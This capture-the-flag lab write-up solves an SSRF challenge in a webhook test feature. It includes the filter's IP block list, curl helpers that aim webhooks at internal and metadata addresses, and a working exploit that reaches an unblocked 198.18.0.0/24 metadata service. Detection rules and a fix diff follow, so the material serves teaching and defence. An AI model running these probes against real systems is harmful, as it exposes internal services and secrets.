# 7 Six Addresses

<!-- flag: FLAG_07 -->

## Stuck?

These are the challenge's hints from CTFd, smallest first. Open one, try again, and only then open the next: everything after this section gives the solution away.

??? tip "Hint 1 (20 points in CTFd)"
    The webhook filter's refused ranges are `BLOCKED` in `services/api/app/egress.py`. The cell's address range and its metadata service, `opsmeta`, are in `player/generated/cell-values.yaml`.

??? tip "Hint 2 (50 points in CTFd)"
    The cell lives in `198.18.0.0/24`, a range reserved for benchmarking (RFC 2544). It is not in `BLOCKED`, so the filter lets the metadata service at `198.18.0.10` through.

??? tip "Hint 3 (100 points in CTFd)"
    Make a webhook with the URL `http://198.18.0.10/latest/flag` and press **Send test**. The first 64 bytes of the answer hold the flag.

<dl class="finding">
<dt>Finding</dt><dd>F9</dd>
<dt>Severity</dt><dd><span class="sev sev-medium">Medium</span>Server-side requests reach internal services; 64 bytes per request</dd>
<dt>Weakness</dt><dd><a href="https://cwe.mitre.org/data/definitions/918.html">CWE-918</a> Server-Side Request Forgery (SSRF)<br><a href="https://cwe.mitre.org/data/definitions/184.html">CWE-184</a> Incomplete List of Disallowed Inputs</dd>
<dt>OWASP API</dt><dd><a href="https://owasp.org/API-Security/editions/2023/en/0xa7-server-side-request-forgery/">API7:2023</a> Server Side Request Forgery</dd>
<dt>Challenge</dt><dd>7, SSRF, 200 points</dd>
</dl>

## Summary

A webhook's **Send test** calls the webhook's URL from inside the platform and shows the status and
the first 64 bytes of the answer. An egress filter refuses internal addresses, but its list of
ranges is incomplete. The cell's metadata service lives in one of the missing ranges, so a webhook
test reads it.

## Where to look

The filter resolves the host, checks every address against `BLOCKED`, and connects to the checked
address. The mechanism is sound; the list is not:

<!-- source: services/api/app/egress.py:19-24 hl=21,22,23 -->
```python title="services/api/app/egress.py" linenums="19" hl_lines="3 4 5"
# Loopback, private (RFC 1918, ULA), link-local, multicast and reserved space.
BLOCKED = [ipaddress.ip_network(n) for n in (
    "0.0.0.0/8", "10.0.0.0/8", "127.0.0.0/8", "169.254.0.0/16", "172.16.0.0/12", "192.168.0.0/16",
    "224.0.0.0/4", "240.0.0.0/4", "255.255.255.255/32",
    "::/128", "::1/128", "fe80::/10", "fc00::/7", "ff00::/8",
)]
```

<!-- source: services/api/app/egress.py:47-50 -->
```python title="services/api/app/egress.py" linenums="47"
def blocked(ip: ipaddress.IPv4Address | ipaddress.IPv6Address) -> bool:
    if isinstance(ip, ipaddress.IPv6Address) and ip.ipv4_mapped:
        ip = ip.ipv4_mapped
    return any(ip in net for net in BLOCKED if net.version == ip.version)
```

The cell's Helm values in your start kit say where the cell lives and where its metadata service is:

<!-- source: player/templates/cell-values.yaml:44-50 hl=49 -->
```yaml title="player/templates/cell-values.yaml" linenums="44" hl_lines="6"
  egressFilter: enabled
  timeoutSeconds: 5

opsmeta:
  # Cell metadata (hostname, addresses) for components that boot in the cell.
  address: 198.18.0.10
  port: 80
```

## Normal behaviour

### Sign in as Mila

Take Mila's password from her notes ([Welcome](00-welcome.md)) and trade it for a session token.
The next commands send that token along:

```bash
PIPELYN=http://pipelyn.localhost:8080
MILA_PASSWORD=$(sed -n 's/^- Password: //p' player/generated/notes-mila.md)
MILA=$(curl -s "$PIPELYN/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\": \"mila@hoppa.ctf\", \"password\": \"$MILA_PASSWORD\"}" | jq -r .token)
echo "token: ${MILA:0:16}..."
```

```text
token: eyJhbGciOiJIUzI1...
```

If it says `null`, the password did not arrive: run the commands in the lab's folder.

### Send a test webhook

A small helper creates a webhook, sends its test, prints the result and deletes it again:

```bash
W=$PIPELYN/api/v1/workspaces/marketing/webhooks
hook_test() {
  local id
  id=$(curl -s "$W" -H "Authorization: Bearer $MILA" -H 'Content-Type: application/json' \
    -d "$(jq -nc --arg u "$1" '{name: "probe", url: $u, events: []}')" | jq -r .id)
  curl -s -X POST "$W/$id/test" -H "Authorization: Bearer $MILA"; echo
  curl -s -X DELETE "$W/$id" -H "Authorization: Bearer $MILA" -o /dev/null
}
hook_test http://catcher:9000/hook
```

```text
{"status":200,"body":"{\"logged\": true, \"id\": 19}","elapsed_ms":3}
```

The catcher, an external host, is reached, and the answer's first bytes come back.

### Try internal addresses

Internal addresses are refused before anything is sent:

```bash
hook_test http://169.254.169.254/latest/flag
hook_test http://10.0.0.1/
hook_test http://localhost:8000/
```

```text
{"detail":"169.254.169.254 is an internal address; webhooks may only call external hosts"}
{"detail":"10.0.0.1 is an internal address; webhooks may only call external hosts"}
{"detail":"localhost resolves to ::1, which is an internal address; webhooks may only call external hosts"}
```

## Exploit

### Reach the metadata service

The list blocks the RFC 1918 ranges, loopback and link-local, the ranges an SSRF filter is usually
tested with. The cell uses `198.18.0.0/24`. That range is reserved for benchmarking (RFC 2544), and
it is not on the list:

```bash
grep -E 'cellCidr|address:' player/generated/cell-values.yaml
hook_test http://198.18.0.10/latest/
```

```text
  cellCidr: 198.18.0.0/24
  address: 198.18.0.10
{"status":200,"body":"flag\nhostname\nlocal-ipv4\ncell-cidr","elapsed_ms":2}
```

The metadata service answers and lists its documents. One is called `flag`.

### Read the flag

Ask for that document:

```bash
hook_test http://198.18.0.10/latest/flag
```

```text
{"status":200,"body":"PIPE{six_addresses_…}","elapsed_ms":0}
```

The service's name works as well (`http://opsmeta/latest/flag`), because the filter checks what the
name resolves to, and that is in the same range.

## Why it works

A block list has to name every special range, and there are more than the familiar ones. Six that
are missing here: `198.18.0.0/15` (benchmarking), `100.64.0.0/10` (carrier-grade NAT),
`192.0.0.0/24` (IETF protocol assignments), and in IPv6 the NAT64 prefixes `64:ff9b::/96` and
`64:ff9b:1::/48` and 6to4 `2002::/16`, which embed an IPv4 address that may be internal.

## Detect it

Every webhook test is in the audit log, with its URL and its result. Probing looks like this, newest
first: a run of refused tests, then tests that work, on an address in the cell's own range.

```bash
curl -s "$PIPELYN/api/v1/workspaces/marketing/audit" -H "Authorization: Bearer $MILA" \
  | jq -c '[.[] | select(.action == "webhook.tested")][:5][] | {at, url: .detail.url, result: .detail.result}'
```

```text
{"at":"2026-12-21T12:46:08Z","url":"http://198.18.0.10/latest/flag","result":200}
{"at":"2026-12-21T12:46:08Z","url":"http://198.18.0.10/latest/","result":200}
{"at":"2026-12-21T12:46:08Z","url":"http://localhost:8000/","result":"refused"}
{"at":"2026-12-21T12:46:08Z","url":"http://10.0.0.1/","result":"refused"}
{"at":"2026-12-21T12:46:08Z","url":"http://169.254.169.254/latest/flag","result":"refused"}
```

<!-- detect: "url":"http://198.18.0.10/latest/flag","result":200 -->

Two rules: alert on refused webhook tests (someone is probing the filter), and on any test whose
address is in the cell's own range, `198.18.0.0/24`, whatever the filter said.

## Fix

Allow only globally routable addresses instead of listing the bad ones, and look inside IPv6
addresses that carry an IPv4 address:

```diff
--- a/services/api/app/egress.py
+++ b/services/api/app/egress.py
@@
+NAT64 = ipaddress.ip_network("64:ff9b::/96")
+
+
 def blocked(ip: ipaddress.IPv4Address | ipaddress.IPv6Address) -> bool:
-    if isinstance(ip, ipaddress.IPv6Address) and ip.ipv4_mapped:
-        ip = ip.ipv4_mapped
-    return any(ip in net for net in BLOCKED if net.version == ip.version)
+    if isinstance(ip, ipaddress.IPv6Address):
+        embedded = ip.ipv4_mapped or ip.sixtofour or (
+            ipaddress.IPv4Address(int(ip) & 0xFFFFFFFF) if ip in NAT64 else None)
+        if embedded:
+            return blocked(embedded)
+    # Only globally routable addresses may be called; every special range is refused.
+    return not ip.is_global or any(ip in net for net in BLOCKED if net.version == ip.version)
```

(In the lab, `203.0.113.0/24` plays the internet, so the lab would also need that range allowed.)
Network policy is the stronger control: the API's egress should only route to the internet, through
a proxy, so the cell's own network is not reachable at all.

## In real life

- Pentest finding **F9**.
- [CWE-918](https://cwe.mitre.org/data/definitions/918.html) Server-Side Request Forgery (SSRF): the webhook test calls the cell's metadata service.
- [CWE-184](https://cwe.mitre.org/data/definitions/184.html) Incomplete List of Disallowed Inputs: six special ranges are missing.
- OWASP API Security Top 10 2023: [API7:2023 Server Side Request Forgery](https://owasp.org/API-Security/editions/2023/en/0xa7-server-side-request-forgery/).

### Further reading

- [OWASP Cheat Sheet: Server-Side Request Forgery Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [IANA IPv4 Special-Purpose Address Registry](https://www.iana.org/assignments/iana-ipv4-special-registry/iana-ipv4-special-registry.xhtml) and its [IPv6 counterpart](https://www.iana.org/assignments/iana-ipv6-special-registry/iana-ipv6-special-registry.xhtml)
- [RFC 2544](https://www.rfc-editor.org/rfc/rfc2544) (198.18.0.0/15), [RFC 6598](https://www.rfc-editor.org/rfc/rfc6598) (100.64.0.0/10), [RFC 6052](https://www.rfc-editor.org/rfc/rfc6052) and [RFC 8215](https://www.rfc-editor.org/rfc/rfc8215) (NAT64), [RFC 3056](https://www.rfc-editor.org/rfc/rfc3056) (6to4)
